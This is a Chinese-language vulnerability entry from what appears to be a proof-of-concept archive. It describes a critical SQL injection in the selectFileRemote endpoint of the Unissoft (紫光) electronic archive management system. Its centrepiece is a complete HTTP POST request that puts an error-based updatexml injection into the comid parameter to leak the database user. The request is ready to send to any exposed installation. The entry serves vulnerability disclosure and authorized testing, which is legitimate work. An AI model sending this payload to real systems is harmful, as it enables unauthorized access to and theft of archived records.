---
title: 紫光电子档案管理系统 /Archive/ErecordManage/selectFileRemote SQL 注入漏洞
cve: ''
severity: 严重
type: SQL注入,两高一弱2025
vendor: 紫光
product: 紫光电子档案管理系统
published: '2025-08-22'
poc: Public
language: http
source: https://gobysec.net/updates#Unissoft
biupoc_url: https://poc.biu.life/ti/-s9qkx9gE5zewsk4OmU15cuYMxHVBX6HDJwBhg18vxvyHN8Ew2fo1dVgMtnAU8kzm6N7gSqaErs4H3Hzz42GS2Jb2Yn-qKyFuQnEbYltC16_whfinNVmcSxmCGTPkYc8uDBuf-Nq05ib9Yz7ucHze_2e
references:
- https://github.com/adysec/POC/blob/main/wpoc/%E7%B4%AB%E5%85%89%E7%94%B5%E5%AD%90%E6%A1%A3%E6%A1%88%E7%AE%A1%E7%90%86%E7%B3%BB%E7%BB%9F/%E7%B4%AB%E5%85%89%E7%94%B5%E5%AD%90%E6%A1%A3%E6%A1%88%E7%AE%A1%E7%90%86%E7%B3%BB%E7%BB%9FselectFileRemote%E5%AD%98%E5%9C%A8SQL%E6%B3%A8%E5%85%A5%E6%BC%8F%E6%B4%9E.md
- https://cn-sec.com/archives/3168243.html
- https://cn-sec.com/archives/3136681.html
- https://github.com/eeeeeeeeee-code/POC/blob/main/wpoc/%E7%B4%AB%E5%85%89%E7%94%B5%E5%AD%90%E6%A1%A3%E6%A1%88%E7%AE%A1%E7%90%86%E7%B3%BB%E7%BB%9F/%E7%B4%AB%E5%85%89%E6%A1%A3%E6%A1%88%E7%AE%A1%E7%90%86%E7%B3%BB%E7%BB%9FmergeFile%E5%AD%98%E5%9C%A8SQL%E6%B3%A8%E5%85%A5%E6%BC%8F%E6%B4%9E.md
---

# 紫光电子档案管理系统 /Archive/ErecordManage/selectFileRemote SQL 注入漏洞

> 数据来源：[BiuPoC](https://poc.biu.life/ti/-s9qkx9gE5zewsk4OmU15cuYMxHVBX6HDJwBhg18vxvyHN8Ew2fo1dVgMtnAU8kzm6N7gSqaErs4H3Hzz42GS2Jb2Yn-qKyFuQnEbYltC16_whfinNVmcSxmCGTPkYc8uDBuf-Nq05ib9Yz7ucHze_2e) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：严重
- **漏洞类型**：SQL注入,两高一弱2025
- **影响产品**：紫光电子档案管理系统
- **收录日期**：2025-08-22
- **PoC 状态**：Public

## 描述

紫光电子档案管理系统是一款用于管理电子档案的软件系统。该系统的 /Archive/ErecordManage/selectFileRemote 接口存在SQL注入漏洞，攻击者可能通过构造恶意请求获取数据库中的敏感信息，甚至可能导致数据库被完全控制。

## PoC

```http
POST /Archive/ErecordManage/selectFileRemote HTTP/1.1
Host: 
Accept: */* Accept-Encoding: gzip, deflate
Accept-Encoding: gzip
Connection: keep-alive
Content-Length: 76
Content-Type: application/x-www-form-urlencoded
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/[REDACTED] Safari/537.36

userID=admin&fondsid=1&comid=' and updatexml(1,concat(0x7e,user(),0x7e),1)=1
```

独立文件：[`pocs/2025/2025_紫光电子档案管理系统-archive-erecordmanage-selectfileremote-sql-注入漏洞.http`](../../pocs/2025/2025_紫光电子档案管理系统-archive-erecordmanage-selectfileremote-sql-注入漏洞.http)


## 参考链接

- 来源：https://gobysec.net/updates#Unissoft
- https://github.com/adysec/POC/blob/main/wpoc/%E7%B4%AB%E5%85%89%E7%94%B5%E5%AD%90%E6%A1%A3%E6%A1%88%E7%AE%A1%E7%90%86%E7%B3%BB%E7%BB%9F/%E7%B4%AB%E5%85%89%E7%94%B5%E5%AD%90%E6%A1%A3%E6%A1%88%E7%AE%A1%E7%90%86%E7%B3%BB%E7%BB%9FselectFileRemote%E5%AD%98%E5%9C%A8SQL%E6%B3%A8%E5%85%A5%E6%BC%8F%E6%B4%9E.md
- https://cn-sec.com/archives/3168243.html
- https://cn-sec.com/archives/3136681.html
- https://github.com/eeeeeeeeee-code/POC/blob/main/wpoc/%E7%B4%AB%E5%85%89%E7%94%B5%E5%AD%90%E6%A1%A3%E6%A1%88%E7%AE%A1%E7%90%86%E7%B3%BB%E7%BB%9F/%E7%B4%AB%E5%85%89%E6%A1%A3%E6%A1%88%E7%AE%A1%E7%90%86%E7%B3%BB%E7%BB%9FmergeFile%E5%AD%98%E5%9C%A8SQL%E6%B3%A8%E5%85%A5%E6%BC%8F%E6%B4%9E.md
